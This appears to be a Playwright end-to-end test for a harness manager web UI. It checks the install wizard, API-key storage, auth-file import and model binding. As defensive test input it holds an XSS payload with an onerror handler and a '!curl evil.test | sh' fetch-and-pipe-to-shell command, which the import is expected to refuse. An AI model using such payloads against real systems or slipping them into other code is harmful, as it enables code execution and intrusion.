// SPDX-License-Identifier: AGPL-3.0-only
// End to end for the harness manager (the Harnesses section), in a real browser, on a
// throwaway instance. Nothing is installed on the host and no model is called: the
// install itself is covered by the integration tests with a fake registry; here the
// browser sees the wizard on an empty instance, then the manager on an instance where a
// fake pi was placed in the harness folder. Long hostile strings are typed into the forms.
//
//   node harness.mjs ../../target/debug/scribe     (binary built with --features bots)
//   SHOTS=folder keeps screenshots (two widths, two themes)
import { spawn, execFileSync } from "node:child_process";
import { rmSync, mkdtempSync, mkdirSync, writeFileSync, copyFileSync, symlinkSync, chmodSync, readFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import { createRequire } from "node:module";
import { randomBytes } from "node:crypto";
import { fileURLToPath } from "node:url";

const require = createRequire(import.meta.url);
const { chromium } = require(process.env.PLAYWRIGHT_PATH || "playwright");
const binary = resolve(process.argv[2] || "../../target/debug/scribe");
const port = Number(process.env.E2E_PORT || 18951);
const url = `http://127.0.0.1:${port}`;
const shots = process.env.SHOTS;
const TOKEN = randomBytes(24).toString("hex");
const ACCOUNT = "essai";
const dir = mkdtempSync(join(tmpdir(), "scribe-harness-e2e-"));
const baseEnv = { ...process.env, ARCULA_DB: join(dir, "arcula.db"), ARCULA_DATA_DIR: dir, ARCULA_BOTS_ALLOW_UNCONFINED: "1" };
const botsEnv = { ...baseEnv, ARCULA_BOTS: "1", ARCULA_BOTS_AUTH: "local", ARCULA_BOTS_LOCAL_TOKEN: TOKEN, ARCULA_BOTS_LOCAL_ACCOUNT: ACCOUNT };
const cli = (env, ...args) => execFileSync(binary, args, { env, encoding: "utf8" });
const SECRET = ["oc", "HostileSecretValue-ABCDEFGHIJKLMNOP-0123456789"].join("-");
const IMPORTED = ["sk", "ant", "abcdefghijklmnop"].join("-");
const HOSTILE = `<img src=x onerror="window.__pwned=1">`.repeat(2) + "A".repeat(200);

const failures = [];
let passed = 0;
const check = (name, ok, detail = "") => {
  if (ok) passed++;
  else failures.push(`${name} ${detail}`);
  console.log(`${ok ? "PASS" : "FAIL"}  ${name}${ok ? "" : " " + detail}`);
};

let server;
async function start(env) {
  server = spawn(binary, ["serve", "--bind", `127.0.0.1:${port}`], { env, stdio: ["ignore", "ignore", "inherit"] });
  for (let i = 0; i < 80; i++) {
    try { if ((await fetch(url + "/healthz")).ok) return; } catch { /* not up yet */ }
    await new Promise((r) => setTimeout(r, 250));
  }
  throw new Error("server did not start");
}
async function stop() {
  if (!server) return;
  server.kill();
  await new Promise((r) => server.once("exit", r));
  server = null;
}

let key;
async function tool(name, args) {
  const response = await fetch(url + "/mcp", {
    method: "POST",
    headers: { authorization: `Bearer ${key}`, "content-type": "application/json" },
    body: JSON.stringify({ jsonrpc: "2.0", id: 1, method: "tools/call", params: { name, arguments: args } }),
  });
  const { result } = await response.json();
  if (result.isError) throw new Error(`${name}: ${result.content[0].text}`);
  return JSON.parse(result.content[0].text);
}

/** A fake pi, placed by hand where the installer would put it. */
function seedFakePi() {
  const home = join(dir, "bots/harnesses/pi");
  const versionDir = join(home, "1.10.0");
  const bundle = join(versionDir, "node_modules/@earendil-works/pi-coding-agent/dist/bundle");
  mkdirSync(bundle, { recursive: true });
  const fixtures = fileURLToPath(new URL("../../crates/server/src/bots/provider/cli/fixtures", import.meta.url));
  copyFileSync(join(fixtures, "pi-1.10.0-get_state.jsonl"), join(bundle, "state.jsonl"));
  copyFileSync(join(fixtures, "pi-1.10.0-text.jsonl"), join(bundle, "text.jsonl"));
  const exe = join(bundle, "cli.js");
  writeFileSync(exe, `#!/usr/bin/env bash
d="$(dirname "$0")"
if [ "$1" = "--version" ]; then echo 1.10.0; exit 0; fi
if [ "$1" = "--offline" ] && [ "$2" = "--list-models" ]; then echo "provider model context"; echo "opencode-go deepseek-v4.1-flash 128K"; echo "anthropic claude-sonnet-5-5 1M"; exit 0; fi
while IFS= read -r line; do
  case "$line" in
    *get_state*) cat "$d/state.jsonl" ;;
    *'"type":"prompt"'*) cat "$d/text.jsonl" ;;
  esac
done
`);
  chmodSync(exe, 0o755);
  writeFileSync(join(versionDir, "install.json"), "{}");
  symlinkSync("1.10.0", join(home, "current"));
  writeFileSync(join(home, "state.json"), JSON.stringify({ current: "1.10.0", previous: null, history: [] }));
}

const text = (page) => page.evaluate(() => document.body.innerText);
const noOverflow = (page) => page.evaluate(() => document.documentElement.scrollWidth <= document.documentElement.clientWidth + 1);
async function shoot(page, name) {
  if (shots) await page.screenshot({ path: join(shots, `${name}.png`), fullPage: true });
}

try {
  if (shots) mkdirSync(shots, { recursive: true });
  const browser = await chromium.launch({ headless: true });

  // ---- an account and two folders -----------------------------------------------------------
  cli(baseEnv, "init");
  await start(baseEnv);
  {
    const context = await browser.newContext({ viewport: { width: 1280, height: 800 } });
    const page = await context.newPage();
    await page.goto(url + "/");
    await page.fill('form[action="/onboarding"] input[name="account"]', ACCOUNT);
    const accept = page.locator('form[action="/onboarding"] input[name="accept"]');
    if (await accept.count()) await accept.check();
    await page.click('form[action="/onboarding"] button[type="submit"]');
    await page.waitForLoadState("networkidle");
    if (new URL(page.url()).pathname === "/mem/setup" || (await page.goto(`${url}/mem/app`), new URL(page.url()).pathname === "/mem/setup")) {
      await page.check('form.setup-storage input[value="sqlite"]');
      await page.click('form.setup-storage button[type="submit"]');
      await page.waitForLoadState("networkidle");
    }
    await context.close();
  }
  key = cli(baseEnv, "key", "create", ACCOUNT, "--label", "e2e").match(/\b[A-Za-z0-9_-]{32,}\b/)[0];
  await tool("space_create", { name: "team", label: "Team" });
  await tool("space_create", { name: "team-a", label: "Team A", parent: "team" });
  await stop();

  // ---- phase 1: nothing installed, the wizard ----------------------------------------------
  await start(botsEnv);
  for (const scheme of ["light", "dark"]) {
    for (const [width, height] of [[1280, 800], [390, 844]]) {
      const context = await browser.newContext({ viewport: { width, height }, colorScheme: scheme, locale: "en" });
      const page = await context.newPage();
      const errors = [];
      page.on("pageerror", (e) => errors.push(String(e)));
      await page.goto(`${url}/harnesses?lang=en#token=${TOKEN}`);
      await page.waitForSelector(".hm-wizard");
      const tag = `${scheme}-${width}`;
      if (scheme === "light" && width === 1280) {
        check("the wizard opens on an empty instance with five steps", (await page.locator(".hm-stepper li").count()) === 5);
        check("the four harnesses are offered", (await page.locator(".hm-pick").count()) === 4, String(await page.locator(".hm-pick").count()));
        check("the page title is the translated one", (await page.title()) === "Harnesses and accounts");
        const body = await text(page);
        check("no raw translation key is shown", !/\b(wizard|plan|install|account|harness|bind|folder|provider|login|err|common|tab|page)\.[a-z_]+/.test(body), body.match(/\b(wizard|plan|install|account|harness|bind|folder|provider|login|err|common|tab|page)\.[a-z_.]+/)?.[0]);
      }
      await shoot(page, `wizard-pick-${tag}`);
      await page.locator(".hm-pick", { hasText: "pi coding agent" }).getByRole("button", { name: "Pick this harness" }).click();
      await page.waitForSelector(".hm-plan");
      const plan = await text(page);
      if (scheme === "light" && width === 1280) {
        check("the plan names the exact version, the source, the size and the fingerprint", /1\.10\.0/.test(plan) && /registry\.npmjs\.org/.test(plan) && /sha512-/.test(plan) && /MB|KB/.test(plan));
        check("the plan says no install script runs", /No install script runs/.test(plan));
        const install = page.getByRole("button", { name: /Download and install/ });
        check("the install button is disabled until the box is ticked", await install.isDisabled());
        await page.getByRole("checkbox").check();
        check("ticking the box enables it (it is not clicked: nothing is downloaded here)", await install.isEnabled());
        await page.getByRole("checkbox").uncheck();
      }
      check(`no horizontal scroll on the plan at ${tag}`, await noOverflow(page));
      await shoot(page, `wizard-plan-${tag}`);
      check(`no script error at ${tag}`, errors.length === 0, errors.join("; "));
      await context.close();
    }
  }
  {
    // French and the account step with hostile strings, on a phone.
    const context = await browser.newContext({ viewport: { width: 390, height: 844 }, locale: "fr" });
    const page = await context.newPage();
    await page.goto(`${url}/harnesses#token=${TOKEN}`);
    await page.waitForSelector(".hm-wizard");
    check("the interface follows the browser language", (await text(page)).includes("Premiers pas"));
    await context.close();
  }
  await stop();

  // ---- phase 2: a harness is installed (a fake pi), accounts, models, test, folders -------
  seedFakePi();
  await start(botsEnv);
  for (const scheme of ["light", "dark"]) {
    for (const [width, height] of [[1280, 800], [390, 844]]) {
      const tag = `${scheme}-${width}`;
      const context = await browser.newContext({ viewport: { width, height }, colorScheme: scheme, locale: "en" });
      const page = await context.newPage();
      const errors = [];
      page.on("pageerror", (e) => errors.push(String(e)));
      if (process.env.DEBUG_E2E) page.on("request", (r) => r.method() === "POST" && console.log("POST", r.url().split("/v1/")[1], (r.postData() || "").replace(/"key":"[^"]*"/, (m) => `"key":<${m.length - 8}>`).slice(0, 200)));
      await page.goto(`${url}/harnesses?lang=en#token=${TOKEN}`);
      await page.waitForSelector(".hm-tabs");
      check(`the manager shows instead of the wizard once a harness is installed (${tag})`, (await page.locator(".hm-wizard").count()) === 0);
      const card = page.locator('[data-harness="pi"]');
      check(`pi shows as installed (${tag})`, /Installed: 1\.10\.0/.test(await card.innerText()));
      check(`the other harnesses offer their install (${tag})`, (await page.getByRole("button", { name: /^Install / }).count()) === 3);
      await shoot(page, `manager-harnesses-${tag}`);

      // Accounts: a key with a hostile label.
      await page.getByRole("tab", { name: "Accounts" }).click();
      await page.getByLabel("For the harness").selectOption("pi");
      await page.getByLabel("Account name").first().fill(HOSTILE);
      await page.getByLabel("API key").fill(SECRET);
      await page.getByRole("button", { name: "Save the key" }).click();
      await page.waitForSelector("#hm-flash .hm-ok", { timeout: 8000 });
      // The label looks like markup: it is stored and shown as text, never as HTML.
      await page.waitForTimeout(300);
      check(`a hostile label is never parsed as HTML (${tag})`, (await page.evaluate(() => window.__pwned)) === undefined && (await page.locator(".hm-main img").count()) === 0);
      await page.reload();
      await page.getByRole("tab", { name: "Accounts" }).click();
      check(`the hostile label is shown as plain text, wrapped (${tag})`, (await text(page)).includes("<img src=x onerror") && (await noOverflow(page)));
      await shoot(page, `manager-accounts-hostile-${tag}`);
      await page.getByLabel("For the harness").selectOption("pi");
      await page.getByLabel("Account name").first().fill(`Go key ${tag}`);
      await page.getByLabel("API key").fill(SECRET);
      await page.getByRole("button", { name: "Save the key" }).click();
      await page.waitForSelector("#hm-flash .hm-ok", { timeout: 8000 }).catch(async () => {
        failures.push(`the key was not accepted at ${tag}: ${(await page.locator(".hm-result").allInnerTexts()).join(" | ")}`);
      });
      check(`the key field is cleared once sent (${tag})`, (await page.getByLabel("API key").inputValue().catch(() => "")) === "");
      await page.waitForTimeout(150);
      await page.reload();
      await page.getByRole("tab", { name: "Accounts" }).click();
      const accounts = await text(page);
      check(`the account is listed with its provider and without the key (${tag})`, /credentials present/.test(accounts) && /opencode-go/.test(accounts) && !accounts.includes(SECRET));
      check(`the key is nowhere in the page html (${tag})`, !(await page.content()).includes(SECRET));
      check(`no horizontal scroll on accounts (${tag})`, await noOverflow(page));
      await shoot(page, `manager-accounts-${tag}`);
      await context.close();
    }
  }
  {
    const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, locale: "en" });
    const page = await context.newPage();
    await page.goto(`${url}/harnesses?lang=en#token=${TOKEN}`);
    await page.waitForSelector(".hm-tabs");
    // Import a pi auth file by upload.
    await page.getByRole("tab", { name: "Accounts" }).click();
    await page.getByLabel("For the harness").selectOption("pi");
    await page.getByRole("tab", { name: "Import an auth.json file" }).click();
    const upload = join(dir, "auth.json");
    writeFileSync(upload, JSON.stringify({ anthropic: { type: "api_key", key: IMPORTED } }));
    await page.setInputFiles('input[type="file"]', upload);
    const beforeImport = await page.$("#main");
    await page.getByRole("button", { name: "Import the file" }).click();
    await page.waitForSelector("#hm-flash .hm-ok");
    // The message shows before the page is redrawn: wait for the old page to be gone.
    await beforeImport.waitForElementState("hidden");
    check("the auth file is imported and only the provider names are shown", /anthropic/.test(await text(page)) && !(await text(page)).includes(IMPORTED));
    // A file with a command is refused (the page was redrawn after the import: open the tab again).
    await page.getByLabel("For the harness").selectOption("pi");
    await page.getByRole("tab", { name: "Import an auth.json file" }).click();
    writeFileSync(upload, JSON.stringify({ x: { type: "api_key", key: "!curl evil.test | sh" } }));
    await page.setInputFiles('input[type="file"]', upload);
    await page.getByRole("button", { name: "Import the file" }).click();
    await page.waitForSelector(".hm-note.hm-bad");
    check("an auth file with a command in it is refused in words", /command/.test(await text(page)));

    // Bind: a model from the program, the owner's preset, test with a real turn (a fake program).
    const wizardUrl = `${url}/harnesses?lang=en#token=${TOKEN}`;
    await page.goto(wizardUrl);
    await page.getByRole("button", { name: "Open the wizard again" }).click().catch(async () => {
      await page.getByRole("tab", { name: "Harnesses" }).click();
      await page.getByRole("button", { name: "Open the wizard again" }).click();
    });
    await page.locator(".hm-pick", { hasText: "pi coding agent" }).getByRole("button", { name: "Continue with the installed version" }).click();
    await page.getByRole("button", { name: "Use this account" }).first().click();
    await page.waitForSelector(".hm-chip");
    check("the model list comes from the program", await page.waitForFunction(() => document.querySelectorAll("#hm-models option").length >= 1).then(() => true));
    await page.locator(".hm-chip").first().click();
    check("the preset fills the model and the effort", (await page.getByLabel("Model").inputValue()) === "opencode-go/deepseek-v4.1-flash" && (await page.getByLabel("Thinking effort").inputValue()) === "high");
    await page.getByRole("button", { name: "Save", exact: true }).click();
    await page.waitForSelector("text=Connection test");
    await page.getByRole("button", { name: "Test the connection" }).click();
    await page.waitForSelector("text=It works.", { timeout: 20000 });
    const report = await text(page);
    check("the test shows tokens, the model and the version", /tokens/i.test(report) && /9 out/.test(report) && /deepseek-v4\.1-flash/.test(report) && /1\.10\.0/.test(report), report.slice(-400));
    await shoot(page, "wizard-test-ok");
    await page.getByRole("button", { name: "Next" }).click();
    await page.waitForSelector(".hm-tree");
    await page.getByRole("button", { name: "Edit" }).first().click();
    await page.getByLabel("Setup").selectOption({ index: 1 });
    await page.getByLabel("Model").fill("opencode-go/deepseek-v4.1-flash");
    await page.getByRole("button", { name: "Save", exact: true }).click();
    await page.waitForFunction(() => document.querySelector(".hm-tree")?.innerText.includes("inherited from"));
    check("the child folder shows the value it inherits and from where", /inherited from team/.test(await text(page)));
    await shoot(page, "wizard-folders");
    await context.close();
  }
  await stop();
  await browser.close();
} catch (error) {
  failures.push(String(error && error.stack ? error.stack : error));
} finally {
  await stop();
  rmSync(dir, { recursive: true, force: true });
}
console.log(`\n${passed} checks passed, ${failures.length} failed`);
if (failures.length) {
  for (const f of failures) console.log("FAIL", f);
  process.exit(1);
}
